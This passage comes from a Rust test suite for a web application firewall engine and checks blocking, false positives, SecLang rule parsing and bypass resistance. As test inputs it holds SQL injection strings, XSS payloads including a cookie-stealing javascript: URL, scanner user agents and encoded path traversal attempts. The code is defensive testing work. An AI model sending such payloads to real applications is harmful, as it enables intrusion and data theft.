        assert!(d.blocked && d.matched_rules.iter().any(|m| m.category == "rce"));

        // 4. SQLi (URI/Query + Body)
        for q in [
            "id=1+UNION+SELECT+username,password+FROM+users",
            "user=admin'+OR+'1'='1",
            "id=1;WAITFOR+DELAY+'0:0:5'",
            "id=1+AND+SLEEP(5)",
            "q=1;DROP+TABLE+users",
            "t=INFORMATION_SCHEMA.TABLES",
        ] {
            let d = engine.inspect_request("GET", "/search", Some(q), &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "SQLi must block ({q}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "sqli"));
        }
        let p1 = engine.inspect_request("POST", "/api/login", None, &HeaderMap::new(), Some(ip));
        assert!(!p1.blocked);
        let p2 = engine.inspect_body(
            "/api/login",
            Some(ip),
            br#"{"user":"admin' UNION ALL SELECT 1,2,3--","pass":"x"}"#,
            p1,
        );
        assert!(p2.blocked && p2.matched_rules.iter().any(|m| m.category == "sqli"));

        // 5. XSS
        for q in [
            "q=<script>alert(1)</script>",
            "url=javascript:alert(document.cookie)",
            "img=<img+src=x+onerror=alert(1)>",
            "svg=<svg/onload=alert(1)>",
            "f=<iframe+src=evil>",
        ] {
            let d = engine.inspect_request("GET", "/comment", Some(q), &HeaderMap::new(), Some(ip));
            assert!(d.blocked, "XSS must block ({q}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "xss"));
        }

        // 6. Scanners
        for ua in [
            "sqlmap/1.7",
            "Nikto/2.1.6",
            "Nuclei - Open-source project",
            "gobuster/3.6",
        ] {
            let mut h = HeaderMap::new();
            h.insert(header::USER_AGENT, HeaderValue::from_str(ua).unwrap());
            let d = engine.inspect_request("GET", "/", None, &h, Some(ip));
            assert!(d.blocked, "Scanner UA must block ({ua}): {d:?}");
            assert!(d.matched_rules.iter().any(|m| m.category == "scanner"));
        }
    }

    #[test]
    fn owasp_preset_zero_false_positives_on_normal_traffic() {
        let engine = owasp_engine();
        let ip: IpAddr = "198.51.100.25".parse().unwrap();
        let mut h = HeaderMap::new();
        h.insert(
            header::USER_AGENT,
            HeaderValue::from_static(
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            ),
        );
        h.insert(
            header::COOKIE,
            HeaderValue::from_static("session=eyJhbGciOiJIUzI1NiJ9.abc.def; theme=dark"),
        );
        h.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/json"),
        );

        for (method, path, q) in [
            ("GET", "/", None),
            (
                "GET",
                "/api/v1/users/42",
                Some("page=2&limit=50&sort=created_at"),
            ),
            ("GET", "/assets/script.js", None),
            (
                "GET",
                "/blog/union-station-selection",
                Some("q=select+your+option&order=asc"),
            ),
            ("GET", "/docs/environment-variables", None),
            ("POST", "/api/v1/orders", Some("currency=USD")),
            // Regression: RCE 932_110 must NOT false-positive on query parameter separators (&id=, &cat=, &sh=, &nc=, &php=).
            (
                "GET",
                "/items",
                Some("page=1&id=42&cat=books&sh=1&nc=0&php=8&perl=5&ruby=3"),
            ),
            // Regression: XSS 941_120 must NOT false-positive on normal query parameter names (?onchange=, ?onload=).
            (
                "GET",
                "/settings",
                Some("onchange=1&onload=true&onerror=retry&onsubmit=save"),
            ),
        ] {
            let d = engine.inspect_request(method, path, q, &h, Some(ip));
            assert!(
                !d.blocked && !d.detected,
                "False positive on {method} {path} {q:?}: {d:?}"
            );
        }

        // Regression: form bodies with &id=, &cat=, &sh= and cookies with onfocus= must be allowed.
        let mut form_hdrs = h.clone();
        form_hdrs.insert(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/x-www-form-urlencoded"),
        );
        form_hdrs.insert(
            header::COOKIE,
            HeaderValue::from_static("onfocus=1; onchange=2; session=abc"),
        );
        let p1 = engine.inspect_request("POST", "/form", None, &form_hdrs, Some(ip));
        assert!(!p1.blocked && !p1.detected, "cookie false positive: {p1:?}");
        let p2 = engine.inspect_body(
            "/form",
            Some(ip),
            b"name=alice&id=123&cat=books&sh=1&onchange=1&onload=true",
            p1,
        );
        assert!(
            !p2.blocked && !p2.detected,
            "False positive on clean form body: {p2:?}"
        );

        let p1 = engine.inspect_request("POST", "/api/v1/orders", None, &h, Some(ip));
        let clean_body = br#"{"customer":"Alice O'Connor","note":"Dog & cat story; select option 1 or 2 -- thanks!","items":[{"sku":"book-1","qty":2}]}"#;
        let p2 = engine.inspect_body("/api/v1/orders", Some(ip), clean_body, p1);
        assert!(
            !p2.blocked && !p2.detected,
            "False positive on clean JSON body: {p2:?}"
        );
    }

    #[test]
    fn modes_exclusions_and_should_inspect_body_guards() {
        let mut cfg = WafConfig {
            mode: WafMode::DetectionOnly,
            preset_owasp: true,
            inspect_body: true,
            exclude_paths: vec!["/xhttp/*".to_owned(), "/health".to_owned()],
            exclude_ips: vec!["10.0.0.0/8".to_owned()],
            exclude_categories: vec!["scanner".to_owned()],
            exclude_rules: vec![941_100],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();

        // DetectionOnly detects without blocking
        let d = engine.inspect_request(
            "GET",
            "/search",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("203.0.113.5".parse().unwrap()),
        );
        assert!(!d.blocked && d.detected);

        // Excluded path bypasses WAF
        let d = engine.inspect_request(
            "GET",
            "/xhttp/stream",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("203.0.113.5".parse().unwrap()),
        );
        assert!(!d.blocked && !d.detected);

        // Excluded IP bypasses WAF
        let d = engine.inspect_request(
            "GET",
            "/search",
            Some("id=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some("10.1.2.3".parse().unwrap()),
        );
        assert!(!d.blocked && !d.detected);

        // Excluded category (scanner) & excluded rule (941100)
        let mut ua = HeaderMap::new();
        ua.insert(header::USER_AGENT, HeaderValue::from_static("sqlmap/1.8"));
        let d = engine.inspect_request("GET", "/", None, &ua, None);
        assert!(!d.detected);
        let d = engine.inspect_request(
            "GET",
            "/",
            Some("x=<script>1</script>"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d.detected);

        // should_inspect_body: skip WebSocket, gRPC, octet-stream, GET, excluded path/IP
        cfg.mode = WafMode::On;
        let engine = WafEngine::compile(&cfg).unwrap();
        let json_hdrs = {
            let mut m = HeaderMap::new();
            m.insert(
                header::CONTENT_TYPE,
                HeaderValue::from_static("application/json; charset=utf-8"),
            );
            m
        };
        assert!(engine.should_inspect_body(&Method::POST, &json_hdrs, "/api/data", None));
        assert!(!engine.should_inspect_body(&Method::GET, &json_hdrs, "/api/data", None));
        assert!(!engine.should_inspect_body(&Method::POST, &json_hdrs, "/xhttp/up", None));
        assert!(!engine.should_inspect_body(
            &Method::POST,
            &json_hdrs,
            "/api/data",
            Some("10.0.0.1".parse().unwrap()),
        ));

        let mut ws_hdrs = json_hdrs.clone();
        ws_hdrs.insert(header::UPGRADE, HeaderValue::from_static("websocket"));
        assert!(!engine.should_inspect_body(&Method::POST, &ws_hdrs, "/ws", None));

        for ct in [
            "application/grpc",
            "application/grpc+proto",
            "application/octet-stream",
            "image/png",
        ] {
            let mut m = HeaderMap::new();
            m.insert(header::CONTENT_TYPE, HeaderValue::from_static(ct));
            assert!(
                !engine.should_inspect_body(&Method::POST, &m, "/upload", None),
                "{ct}"
            );
        }
        for ct in [
            "application/x-www-form-urlencoded",
            "application/xml",
            "application/problem+json",
            "multipart/form-data; boundary=abc",
            "text/plain",
        ] {
            let mut m = HeaderMap::new();
            m.insert(header::CONTENT_TYPE, HeaderValue::from_static(ct));
            assert!(
                engine.should_inspect_body(&Method::POST, &m, "/submit", None),
                "{ct}"
            );
        }
    }

    #[test]
    fn seclang_parser_handles_directives_continuations_includes_and_rejects_unknown() {
        let dir = std::env::temp_dir().join(format!("raddy-waf-sec-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(
            dir.join("extra.conf"),
            r#"
# Included custom rule with continuation
SecRule REQUEST_HEADERS:User-Agent "@pm badbot evilcrawler" \
    "id:2001,phase:1,deny,status:406,msg:'Blocked bad bot'"
"#,
        )
        .unwrap();

        let mut cfg = WafConfig::default();
        parse_seclang_directives(
            r#"
# Top-level SecLang config
SecRuleEngine On
SecRequestBodyAccess On
SecRequestBodyLimit 65536
SecRequestBodyLimitAction Reject
SecRuleRemoveById 942140 941100-941102
Include extra.conf
SecRule REQUEST_URI|ARGS "@rx (?i)admin-secret" \
    "id:2002,phase:1,deny,status:403,t:lowercase,t:urlDecodeUni,msg:'Secret path blocked'"
SecRule REQUEST_METHOD "!@streq GET" "id:2003,phase:1,log,msg:'Non-GET method'"
"#,
            Some(&dir),
            &mut cfg,
        )
        .unwrap();

        assert_eq!(cfg.mode, WafMode::On);
        assert!(cfg.inspect_body);
        assert_eq!(cfg.max_body_bytes, 65536);
        assert_eq!(cfg.body_limit_action, WafBodyLimitAction::Reject);
        assert!(cfg.exclude_rules.contains(&942_140));
        assert!(cfg.exclude_rules.contains(&941_101));
        assert_eq!(cfg.rules.len(), 3);
        assert_eq!(cfg.included_files.len(), 1);
        assert_eq!(cfg.referenced_files().len(), 1);

        let engine = WafEngine::compile(&cfg).unwrap();
        let mut h = HeaderMap::new();
        h.insert(
            header::USER_AGENT,
            HeaderValue::from_static("MyEvilCrawler/1.0"),
        );
        let d = engine.inspect_request("GET", "/", None, &h, None);
        assert!(d.blocked && d.status == 406 && d.matched_rules[0].id == 2001);

        let d = engine.inspect_request("POST", "/ok", None, &HeaderMap::new(), None);
        assert!(!d.blocked && d.detected && d.matched_rules[0].id == 2003);

        // Unknown SecLang directive MUST error (no silent ignore)
        let mut bad_cfg = WafConfig::default();
        assert!(
            parse_seclang_directives("SecRuleEngin On", None, &mut bad_cfg).is_err(),
            "typo directive must fail"
        );
        assert!(
            parse_seclang_directives(
                "SecRule ARGS \"@bogus foo\" \"id:1,deny\"",
                None,
                &mut bad_cfg
            )
            .is_err()
        );

        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn redos_proof_and_adversarial_malformed_inputs_never_panic() {
        let engine = owasp_engine();
        // Classic ReDoS stress payload (64 KiB repetitive input) must finish in milliseconds.
        let evil = format!("a={}&b={}", "a".repeat(32 * 1024), "<".repeat(32 * 1024));
        let start = Instant::now();
        let _ = engine.inspect_request("GET", "/test", Some(&evil), &HeaderMap::new(), None);
        assert!(
            start.elapsed().as_millis() < 500,
            "WAF must run in linear time without catastrophic backtracking"
        );

        // Invalid UTF-8 & weird percent-encodings in headers/body must never panic.
        let mut weird_hdrs = HeaderMap::new();
        weird_hdrs.insert(
            header::COOKIE,
            HeaderValue::from_bytes(b"a=%ZZ%2%ff\x80\xfe; b=1").unwrap(),
        );
        let p1 = engine.inspect_request(
            "POST",
            "/%ZZ/%2/%c0%af",
            Some("x=%ff%fe"),
            &weird_hdrs,
            None,
        );
        let _ = engine.inspect_body("/%ZZ", None, b"\xff\xfe\x00%25%2%ZZ", p1);
    }

    #[test]
    fn seclang_include_ordering_cycle_depth_and_json_round_trip() {
        let dir = std::env::temp_dir().join(format!("raddy-waf-inc-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        // Ordering: included file sets SecRuleEngine On, caller overrides to DetectionOnly afterward.
        std::fs::write(
            dir.join("base.conf"),
            "SecRuleEngine On\nSecRule ARGS \"@contains trigger\" \"id:3001,deny\"\n",
        )
        .unwrap();
        let mut cfg = WafConfig::default();
        parse_seclang_directives(
            "Include base.conf\nSecRuleEngine DetectionOnly\n",
            Some(&dir),
            &mut cfg,
        )
        .unwrap();
        let engine = WafEngine::compile(&cfg).unwrap();
        assert_eq!(engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            engine.rules.len(),
            1,
            "included rule must not be duplicated"
        );
        let d = engine.inspect_request("GET", "/", Some("x=trigger"), &HeaderMap::new(), None);
        assert!(!d.blocked && d.detected);

        // JSON round-trip preserves equality, overrides, rule count, and referenced_files().
        let json = serde_json::to_string(&cfg).unwrap();
        let decoded: WafConfig = serde_json::from_str(&json).unwrap();
        assert_eq!(decoded, cfg);
        decoded.validate(Some(&dir)).unwrap();
        let roundtrip_engine = WafEngine::compile_with_base(&decoded, Some(&dir)).unwrap();
        assert_eq!(roundtrip_engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            roundtrip_engine.rules.len(),
            1,
            "JSON round-trip must not re-load included file or duplicate rules"
        );
        let d = roundtrip_engine.inspect_request(
            "GET",
            "/",
            Some("x=trigger"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d.blocked && d.detected);
        assert_eq!(decoded.referenced_files().len(), 1);

        // External rules_files must NOT overwrite explicit caller overrides and must dedup by ID.
        let mut override_cfg = WafConfig {
            mode: WafMode::DetectionOnly,
            rules_files: vec![dir.join("base.conf")],
            ..WafConfig::default()
        };
        parse_seclang_directives(
            "SecRule ARGS \"@contains custom_override\" \"id:3001,deny\"\n",
            Some(&dir),
            &mut override_cfg,
        )
        .unwrap();
        let override_engine = WafEngine::compile(&override_cfg).unwrap();
        assert_eq!(override_engine.mode(), WafMode::DetectionOnly);
        assert_eq!(
            override_engine.rules.len(),
            1,
            "inline rule 3001 must override base.conf rule 3001 by ID without duplication"
        );
        let d_old =
            override_engine.inspect_request("GET", "/", Some("x=trigger"), &HeaderMap::new(), None);
        assert!(
            !d_old.detected,
            "overridden base rule pattern must not fire"
        );
        let d_new = override_engine.inspect_request(
            "GET",
            "/",
            Some("x=custom_override"),
            &HeaderMap::new(),
            None,
        );
        assert!(!d_new.blocked && d_new.detected);

        // Nested includes discovered by referenced_files()
        std::fs::write(
            dir.join("leaf.conf"),
            "SecRule ARGS \"@contains leaf\" \"id:3002,deny\"\n",
        )
        .unwrap();
        std::fs::write(dir.join("mid.conf"), "Include leaf.conf\n").unwrap();
        let ref_cfg = WafConfig {
            rules_files: vec![dir.join("mid.conf")],
            ..WafConfig::default()
        };
        let refs = ref_cfg.referenced_files();
        assert_eq!(refs.len(), 2, "expected mid.conf + leaf.conf: {refs:?}");
        ref_cfg.validate(None).unwrap();

        // Circular include rejected
        std::fs::write(dir.join("cyc_a.conf"), "Include cyc_b.conf\n").unwrap();
        std::fs::write(dir.join("cyc_b.conf"), "Include cyc_a.conf\n").unwrap();
        let mut cyc_cfg = WafConfig::default();
        assert!(parse_seclang_directives("Include cyc_a.conf", Some(&dir), &mut cyc_cfg).is_err());

        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn anomaly_scoring_deduplication_cross_phase_and_pass_action() {
        let cfg = WafConfig {
            mode: WafMode::On,
            anomaly_threshold: 5,
            inspect_body: true,
            rules: vec![
                WafRuleConfig {
                    id: 4001,
                    targets: vec![WafTarget::Uri],
                    pattern: "^/allow-me$".to_owned(),
                    case_insensitive: false,
                    negate: false,
                    action: WafAction::Pass,
                    status: None,
                    score: 0,
                    category: Some("allowlist".to_owned()),
                    msg: "allowlist".to_owned(),
                },
                WafRuleConfig {
                    id: 4002,
                    targets: vec![WafTarget::Uri, WafTarget::Query, WafTarget::Body],
                    pattern: "suspect_a".to_owned(),
                    case_insensitive: true,
                    negate: false,
                    action: WafAction::Deny,
                    status: None,
                    score: 3,
                    category: Some("custom".to_owned()),
                    msg: "suspect A".to_owned(),
                },
                WafRuleConfig {
                    id: 4003,
                    targets: vec![WafTarget::Body],
                    pattern: "suspect_b".to_owned(),
                    case_insensitive: true,
                    negate: false,
                    action: WafAction::Deny,
                    status: Some(422),
                    score: 3,
                    category: Some("custom".to_owned()),
                    msg: "suspect B".to_owned(),
                },
            ],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();

        // Same rule matching in URI AND Query must only score once (3 < 5 -> detected, not blocked).
        let p1 = engine.inspect_request(
            "POST",
            "/suspect_a",
            Some("q=suspect_a"),
            &HeaderMap::new(),
            None,
        );
        assert!(!p1.blocked && p1.detected && p1.total_score == 3);
        assert_eq!(p1.matched_rules.len(), 1);

        // Phase 2 body matching rule 4003 adds +3 -> total 6 >= 5 -> blocked with status 422!
        let p2 = engine.inspect_body("/suspect_a", None, b"payload suspect_a suspect_b", p1);
        assert!(p2.blocked && p2.status == 422 && p2.total_score == 6);
        assert_eq!(p2.matched_rules.len(), 2);

        // Pass action short-circuits Phase 1 AND Phase 2.
        let passed = engine.inspect_request(
            "POST",
            "/allow-me",
            Some("q=suspect_a"),
            &HeaderMap::new(),
            None,
        );
        assert!(passed.passed && !passed.blocked && !passed.detected && passed.total_score == 0);
        let p2_passed = engine.inspect_body("/allow-me", None, b"suspect_a suspect_b", passed);
        assert!(p2_passed.passed && !p2_passed.blocked && !p2_passed.detected);
    }

    #[test]
    fn exclude_paths_blocks_dot_segment_and_encoded_traversal_bypass() {
        let cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            exclude_paths: vec!["/xhttp/*".to_owned(), "/health".to_owned()],
            ..WafConfig::default()
        };
        let engine = WafEngine::compile(&cfg).unwrap();
        let ip: IpAddr = "203.0.113.9".parse().unwrap();

        // Legitimate excluded path still bypasses WAF.
        let clean = engine.inspect_request(
            "GET",
            "/xhttp/stream",
            Some("q=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            Some(ip),
        );
        assert!(!clean.blocked && !clean.detected);

        // Traversal / backslash / NUL paths MUST NEVER match exclude_paths.
        for evil_path in [
            "/xhttp/../admin",
            "/xhttp/..",
            "/xhttp/%2e%2e/admin",
            "/xhttp/%2E%2e/admin",
            "/xhttp/%252e%252e/admin",
            "/xhttp/..%2fadmin",
            "/xhttp/%5c../admin",
            "/xhttp/foo%00bar",
            "/xhttp/..;/admin",
        ] {
            assert!(
                !engine.is_excluded(evil_path, Some(ip)),
                "path {evil_path:?} must NOT be excluded"
            );
            let d = engine.inspect_request(
                "GET",
                evil_path,
                Some("q=1+UNION+SELECT+1"),
                &HeaderMap::new(),
                Some(ip),
            );
            assert!(
                d.blocked,
                "traversal attempt under exclude_path must be blocked ({evil_path:?}): {d:?}"
            );
        }
    }

    #[test]
    fn pass_rule_overrides_builtin_owasp_same_target_cross_target_and_phase2() {
        // 1. Custom Pass on Query overrides built-in OWASP SQLi on Query AND skips Phase 2 body.
        let mut cfg = WafConfig {
            mode: WafMode::On,
            preset_owasp: true,
            inspect_body: true,
            ..WafConfig::default()
        };
        parse_seclang_directives(
            r#"
SecRule QUERY_STRING "@contains allow_token=secret" "id:5001,phase:1,pass"
SecRule REQUEST_HEADERS:X-Bypass "@streq trusted-internal" "id:5002,phase:1,pass"
"#,
            None,
            &mut cfg,
        )
        .unwrap();
        let engine = WafEngine::compile(&cfg).unwrap();

        // Same target (Query): matches both OWASP 942_100 (Deny) and 5001 (Pass) -> Pass wins!
        let p1 = engine.inspect_request(
            "POST",
            "/search",
            Some("q=1+UNION+SELECT+1&allow_token=secret"),
            &HeaderMap::new(),
            None,
        );
        assert!(p1.passed && !p1.blocked && !p1.detected, "{p1:?}");
        // Phase 2 body with SQLi is ALSO skipped because prior.passed is true!
        let p2 = engine.inspect_body("/search", None, b"1 UNION SELECT password FROM users", p1);
        assert!(p2.passed && !p2.blocked && !p2.detected, "{p2:?}");

        // Cross-target: Query triggers OWASP 942_100, Header X-Bypass triggers 5002 (Pass) -> Pass wins!
        let mut hdrs = HeaderMap::new();
        hdrs.insert("x-bypass", HeaderValue::from_static("trusted-internal"));
        let p1_hdr =
            engine.inspect_request("POST", "/search", Some("q=1+UNION+SELECT+1"), &hdrs, None);
        assert!(
            p1_hdr.passed && !p1_hdr.blocked && !p1_hdr.detected,
            "{p1_hdr:?}"
        );

        // Without the bypass token/header, OWASP still blocks normally.
        let blocked = engine.inspect_request(
            "GET",
            "/search",
            Some("q=1+UNION+SELECT+1"),
            &HeaderMap::new(),
            None,
        );
        assert!(blocked.blocked && !blocked.passed);
    }

    #[test]
    fn per_header_target_matching_negated_absent_header_remove_range_and_multi_content_type() {
        let mut cfg = WafConfig {
            mode: WafMode::On,
            inspect_body: true,
            ..WafConfig::default()
        };
        let start = Instant::now();
        parse_seclang_directives(
            r#"
SecRuleRemoveById 100001-200000
SecRule REQUEST_HEADERS:Referer "@beginsWith https://evil" "id:6001,phase:1,deny,status:403"
SecRule REQUEST_HEADERS:X-Api-Key "!@streq topsecret" "id:6002,phase:1,deny,status:401"
SecRule REQUEST_BODY "@contains badbody" "id:6003,phase:2,deny"
"#,
            None,
            &mut cfg,
        )
        .unwrap();
        assert!(
            start.elapsed().as_millis() < 500,
            "100,000-ID SecRuleRemoveById range must be O(N log N)"
        );
        assert_eq!(cfg.exclude_rules.len(), 100_000);

        let engine = WafEngine::compile(&cfg).unwrap();

        // Missing X-Api-Key must trigger negated rule 6002 (not bypassed when header is absent!).
        let d_missing = engine.inspect_request("GET", "/api", None, &HeaderMap::new(), None);
        assert!(
            d_missing.blocked && d_missing.status == 401 && d_missing.matched_rules[0].id == 6002,
            "absent header must trigger negated rule: {d_missing:?}"
        );

        // Valid X-Api-Key + unrelated header containing https://evil must be ALLOWED.
        let mut ok_hdrs = HeaderMap::new();
        ok_hdrs.insert("x-api-key", HeaderValue::from_static("topsecret"));
        ok_hdrs.insert("x-other", HeaderValue::from_static("https://evil.example/"));
        let d_ok = engine.inspect_request("GET", "/api", None, &ok_hdrs, None);
        assert!(!d_ok.blocked && !d_ok.detected, "{d_ok:?}");

        // Matching Referer (evaluated directly without "referer: " prefix) must be BLOCKED by 6001.
        let mut evil_ref = ok_hdrs.clone();
        evil_ref.insert(
            header::REFERER,
            HeaderValue::from_static("https://evil.example/phish"),
        );
        let d_ref = engine.inspect_request("GET", "/api", None, &evil_ref, None);
        assert!(
            d_ref.blocked && d_ref.status == 403 && d_ref.matched_rules[0].id == 6001,
            "Referer @beginsWith must match header value directly: {d_ref:?}"
        );

        // Multiple Content-Type headers: non-inspectable first, inspectable second -> MUST inspect!
        let mut multi_ct = HeaderMap::new();
        multi_ct.append(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/octet-stream"),
        );
        multi_ct.append(
            header::CONTENT_TYPE,
            HeaderValue::from_static("application/json; charset=utf-8"),
        );
        assert!(engine.should_inspect_body(&Method::POST, &multi_ct, "/api", None));
    }
}
